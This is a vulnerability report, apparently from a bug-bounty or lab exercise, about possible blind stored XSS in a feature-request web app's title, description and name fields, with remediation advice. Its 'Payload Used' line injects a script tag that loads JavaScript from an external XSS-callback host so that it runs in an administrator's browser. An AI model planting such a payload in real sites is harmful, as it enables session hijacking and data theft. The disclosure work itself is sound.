## Title
Potential Blind Stored XSS in FeatureBoard Feature Requests

## Description

**Affected URL:** https://featureboard.pwnedbox.site/

FeatureBoard stores user-supplied feature titles, descriptions, and submitter names and displays them on the request page and administrative feedback inbox. If these values are rendered without context-appropriate output encoding, stored content may execute JavaScript in a reviewer’s browser. Administrative script execution must be confirmed independently before classifying the issue as confirmed Blind Stored XSS.

## Steps to Reproduce

1. Navigate to https://featureboard.pwnedbox.site/index.php.
2. Use a harmless, authorized proof-of-execution test in the **Feature title**, **What would you like to see?**, and **Your name** fields.
3. Select a category, enter a valid test email address, and click **Publish request**.
4. Open the published request and inspect the stored values.
5. Using an authorized lab account, access the administrative Feedback inbox and locate the request.
6. Record whether the harmless test executes in the administrative context.

**Payload Used:**

```html
'"><script src=https://xss.report/c/yash0801></script>
```

## POC (Proof of Concept)

**Screenshot 1: Test Input Added to Feature Request Fields**

<img width="959" height="498" alt="image" src="https://github.com/user-attachments/assets/f6c1e8d3-9d09-4ff0-941b-6ff5b1cf6e74" />

**Screenshot 2: Published Request and Submitter Details**

<img width="959" height="504" alt="image" src="https://github.com/user-attachments/assets/4ddcfc50-62a5-41aa-84f8-792e3ee42a4a" />

**Screenshot 3: Administrative Authentication Screen**

<img width="959" height="502" alt="image" src="https://github.com/user-attachments/assets/43db4ec0-210b-4eb5-86a7-5d66fe9ea663" />

**Screenshot 4: Stored Request Displayed in the Feedback Inbox**

<img width="959" height="502" alt="image" src="https://github.com/user-attachments/assets/e862cd4a-b6b9-4bff-945e-66d568334cb2" />
<img width="959" height="506" alt="image" src="https://github.com/user-attachments/assets/93fa5847-d011-4211-b736-6ce6a0c1a796" />

**Screenshot 5: Administrative Context Execution Evidence**

<img width="959" height="506" alt="image" src="https://github.com/user-attachments/assets/4aa2e225-9805-4fe2-944b-5508b5a8880e" />

**Screenshot 6: Additional Proof-of-Execution Details**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/d4e8aeb7-4898-4095-86c5-544bf99fe517" />

## Impact

If JavaScript execution is confirmed:

- Information accessible to scripts on the administrative page could be exposed.
- Injected JavaScript could execute within an authenticated administrator’s browser.
- Unauthorized operations may be possible within the affected user's permissions, depending on existing security controls.

## Remediation

- Apply context-aware output encoding to all user-controlled feature request values. For PHP HTML text contexts, use `htmlspecialchars()` with appropriate flags and UTF-8 encoding.
- Validate input and use an allowlist-based HTML sanitizer where rich text is intentionally supported.
- Avoid relying on blacklists of HTML tags or JavaScript methods, as these do not reliably prevent XSS.
- Deploy a restrictive Content Security Policy and use a WAF as supplementary protection rather than a replacement for secure rendering.
